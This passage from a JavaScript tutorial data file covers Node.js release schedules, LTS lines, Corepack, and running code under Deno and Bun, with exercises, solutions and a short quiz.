pnpm install             # runs exactly the pinned pnpm version

# Node 25+ (Corepack no longer bundled):
npm install -g corepack && corepack enable`,
          lang: 'sh',
        },
        {
          h: 'Where to keep learning',
          p: '<ul><li><b>nodejs.org/learn</b> — official guides (asynchronous work, diagnostics, security, TypeScript, testing).</li><li><b>nodejs.org/api</b> — the API reference. Check each feature’s <b>stability index</b> (0 deprecated, 1 experimental, 2 stable, 3 legacy) and the “History” table showing when it was added or changed.</li><li><b>The Node.js blog</b> — release announcements and, importantly, <b>security release</b> notices.</li><li><b>GitHub releases and CHANGELOGs</b> on <code>github.com/nodejs/node</code> — “Notable changes” for every release.</li><li><b>The release schedule</b> in <code>github.com/nodejs/release</code>.</li><li>Framework docs you use daily: expressjs.com, fastify.dev, and the docs of your DB driver and ORM.</li><li>Read the source: Node’s <code>lib/</code> folder is readable JavaScript, and it is the final word on behaviour.</li></ul>',
        },
        {
          h: 'What to learn next',
          p: '<ol><li><b>TypeScript everywhere</b> — strict mode, typing your config, API contracts and DB results.</li><li><b>Databases deeply</b> — SQL, indexes, transactions and isolation, migrations; then Redis data structures.</li><li><b>API design</b> — REST conventions, pagination, idempotency keys, versioning; maybe GraphQL or gRPC.</li><li><b>Testing strategy</b> — unit vs integration vs end-to-end, testing with real databases in containers, contract tests.</li><li><b>Distributed systems basics</b> — queues and events, retries and timeouts, idempotency, eventual consistency, the outbox pattern.</li><li><b>Cloud and containers</b> — Docker, one managed platform well, then Kubernetes concepts, infrastructure as code.</li><li><b>Observability practice</b> — SLOs, error budgets, reading traces and flame graphs during real incidents.</li><li><b>Security</b> — OWASP Top 10 and ASVS, threat modelling, OAuth 2 / OpenID Connect.</li><li><b>Performance internals</b> — V8 optimisation, GC tuning, libuv, worker threads, native addons and WebAssembly.</li></ol><p>The best teacher: build and run one real service end to end — with config, tests, CI, a Dockerfile, metrics, alerts and graceful shutdown — and keep it alive for a few months.</p>',
        },
      ],
      gotchas: [
        'Odd-numbered majors (under the current schedule) are not LTS and reach end-of-life after about 8 months. Don’t put Node 25 in production.',
        'Node 20 reached end-of-life in April 2026. Images still on <code>node:20</code> get no security fixes.',
        '<code>"engines"</code> in package.json only warns by default — it does not stop installs on the wrong version.',
        'Mixing package managers (a <code>package-lock.json</code> and a <code>pnpm-lock.yaml</code>) leads to “works on my machine” dependency trees. Pick one and delete the other lockfile.',
        'Bun and Deno running “most” npm packages is not the same as running <i>your</i> app. Test native addons and framework edge cases before switching.',
        'Corepack is not bundled with Node 25 and later. CI scripts that rely on <code>corepack enable</code> need an explicit install step.',
      ],
      tryit: [
        { task: 'Print your Node version, its LTS codename (if any), V8 version and native module ABI version.', sol: `node -p "[process.version, process.release.lts, process.versions.v8, process.versions.modules].join(' | ')"`, lang: 'sh' },
        { task: 'Add a CI matrix that tests on Node 22, 24 and 26, and fails on deprecation warnings.', sol: `strategy:
  matrix:
    node: [22, 24, 26]
steps:
  - uses: actions/checkout@v4
  - uses: actions/setup-node@v4
    with: { node-version: \${{ matrix.node }}, cache: npm }
  - run: npm ci
  - run: npm test
    env: { NODE_OPTIONS: --throw-deprecation }`, lang: 'yaml' },
        { task: 'Pin your project to Node 24 for developers, npm installs and Docker.', sol: `echo 24 > .nvmrc
npm pkg set engines.node=">=24 <25"
echo "engine-strict=true" >> .npmrc
# Dockerfile: FROM node:24-slim`, lang: 'sh' },
        { task: 'Run a small script with Node and (if installed) Deno and Bun, using only <code>node:</code> APIs. Note any differences.', sol: `// hello.mjs
import os from 'node:os';
import { readFile } from 'node:fs/promises';
console.log(os.platform(), (await readFile('./package.json', 'utf8')).length);

// node hello.mjs
// deno run --allow-read --allow-sys hello.mjs
// bun hello.mjs`, lang: 'mjs' },
      ],
      quiz: [
        { q: 'Under the current (pre-27) schedule, which Node majors become LTS?', opts: ['All of them', 'Odd-numbered ones', 'Even-numbered ones', 'Only every fourth one'], a: 2, why: 'Even majors move to Active LTS in October; odd majors stay Current for a short time and then reach end-of-life.' },
        { q: 'Roughly how long is an LTS line supported in total?', opts: ['6 months', '12 months', 'About 30 months', '10 years'], a: 2, why: 'About a year of Active LTS plus Maintenance LTS adds up to roughly 30 months.' },
        { q: 'In October 2026, which line is <b>Active LTS</b>?', opts: ['Node 20', 'Node 22', 'Node 24', 'Node 25'], a: 2, why: 'Node 24 (Krypton) is Active LTS; Node 22 is in Maintenance; Node 20 is end-of-life.' },
        { q: 'What changes in the announced release model starting with Node 27?', opts: ['Node becomes closed source', 'Majors every month', 'LTS is removed', 'One major per year, and every major becomes LTS, with an Alpha channel beforehand'], a: 3, why: 'The project announced annual April majors, all becoming LTS, with ~6 months of Alpha before release (the plan may still be amended).' },
        { q: 'What does Corepack do?', opts: ['Compiles TypeScript', 'Runs the exact pnpm/Yarn version declared in package.json’s packageManager field', 'Bundles code for production', 'Audits dependencies'], a: 1, why: 'Corepack provides shims that download and run the pinned package-manager version.' },
        { q: 'Which statement about Deno is true?', opts: ['It uses JavaScriptCore', 'It cannot run npm packages', 'It denies file, network and env access unless you grant permissions', 'It is maintained by the Node TSC'], a: 2, why: 'Deno is secure by default: scripts need explicit --allow-* flags. Since Deno 2 it runs most npm packages.' },
      ],
      keywords: ['LTS', 'Active LTS', 'Maintenance LTS', 'end-of-life', 'release schedule', 'OpenJS Foundation', 'TSC', 'Deno', 'Bun', 'pnpm', 'Corepack', 'stability index'],
      docs: [
        ['Node.js releases', 'https://nodejs.org/en/about/previous-releases'],
        ['Evolving the Node.js release schedule', 'https://nodejs.org/en/blog/announcements/evolving-the-nodejs-release-schedule'],
        ['Release schedule (nodejs/release)', 'https://github.com/nodejs/release#release-schedule'],
        ['Node.js Learn', 'https://nodejs.org/en/learn'],
        ['Node.js releases on GitHub', 'https://github.com/nodejs/node/releases'],
        ['Corepack', 'https://github.com/nodejs/corepack'],
      ],
      related: ['install-node', 'what-is-node', 'npm-basics', 'typescript', 'security'],
    },

  ]);
})(window.SD);
